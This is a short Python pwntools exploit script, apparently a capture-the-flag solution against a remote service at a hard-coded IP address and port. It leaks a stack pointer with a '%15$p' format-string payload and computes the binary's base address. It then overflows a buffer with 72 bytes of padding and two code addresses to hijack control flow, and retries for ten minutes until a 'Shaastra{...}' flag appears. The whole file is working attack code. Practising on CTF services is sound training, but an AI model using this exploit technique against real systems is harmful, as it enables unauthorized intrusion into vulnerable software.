#!/usr/bin/env python3
from pwn import *
import time,sys,re
context.arch='amd64'; context.log_level='error'
HOST,PORT='34.14.161.157',5000
MAIN_OFF=0x120c; PF_OFF=0x1169; RET_OFF=0x1202

def attempt():
    p=remote(HOST,PORT,timeout=8)
    try:
        p.recvuntil(b'Enter input: ',timeout=5)
        p.sendline(b'%15$p')
        leak=int(p.recvline(timeout=5).strip(),16)
        base=leak-MAIN_OFF
        if base & 0xfff: 
            p.close(); return None
        p.recvuntil(b'Enter input again: ',timeout=5)
        p.sendline(b'A'*72+p64(base+RET_OFF)+p64(base+PF_OFF))
        data=p.recvall(timeout=5)
        p.close()
        return data
    except Exception as e:
        try:p.close()
        except:pass
        return None

deadline=time.time()+600
n=0
while time.time()<deadline:
    n+=1
    try:
        d=attempt()
    except Exception as e:
        d=None
    if d:
        s=d.decode(errors='replace')
        m=re.search(r'Shaastra\{[^}]*\}',s)
        if m:
            print("FLAG:",m.group(0)); sys.exit(0)
        if s.strip():
            print("[try %d] got output:\n%s"%(n,s))
    if n%10==0: print("[try %d] still trying..."%n)
    time.sleep(2)
print("gave up after",n,"tries")
